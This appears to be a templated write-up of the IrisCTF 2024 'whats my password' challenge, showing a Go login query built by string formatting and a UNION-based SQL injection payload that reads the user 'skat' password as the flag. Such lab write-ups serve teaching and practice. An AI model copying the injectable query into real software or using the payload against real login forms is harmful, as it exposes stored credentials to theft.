# whats my password solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D934B92E6506BC3B`
> Repository: bl4de/ctf
> Original path: 2024/IrisCTF_2024/whats-my-password/whats_my_password_solution.md
> Source: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2024/IrisCTF_2024/whats-my-password/whats_my_password_solution.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 2024
**Difficulty:** 

## Description

[baby] Oh no! Skat forgot their password (again)! Can you help them find it?

## Concept

[baby] Oh no! Skat forgot their password (again)! Can you help them find it?

## Objective

Reproduce the documented solution for whats my password solution and recover the flag.

## Prerequisites

- From setup.sql we know that flag is stored as a password for user skat:

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- setup.sql
- main.go
- main.go (command 2)

## Phases

### analysis: setup.sql

From setup.sql we know that flag is stored as a password for user skat:

Documented artifact:
CREATE TABLE IF NOT EXISTS users ( username text, password text );
INSERT INTO users ( username, password ) VALUES ( "root", "IamAvEryC0olRootUsr");
INSERT INTO users ( username, password ) VALUES ( "skat", "<REDACTED_FLAG>");
INSERT INTO users ( username, password ) VALUES ( "coded", "ilovegolang42");

### analysis: main.go

In main.go, there is an SQL Injection vulnerability in line 65: To obtain the flag, we can use following payload as password: <REDACTED_SECRET> <REDACTED_FLAG>

```go
qstring := fmt.Sprintf("SELECT * FROM users WHERE username = \"%s\" AND password = \"%s\"", input.Username, input.Password)
```

### analysis: main.go (command 2)

In main.go, there is an SQL Injection vulnerability in line 65: To obtain the flag, we can use following payload as password: <REDACTED_SECRET> <REDACTED_FLAG>

Documented artifact:
password" or 1=2 union select username,password from users where username="skat"-- -

## Source

- Repository: `bl4de/ctf`
- Path: `2024/IrisCTF_2024/whats-my-password/whats_my_password_solution.md`
- Commit: `7e48b1a697a898ac7a1e6856a91041afa529a8be`
- URL: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2024/IrisCTF_2024/whats-my-password/whats_my_password_solution.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
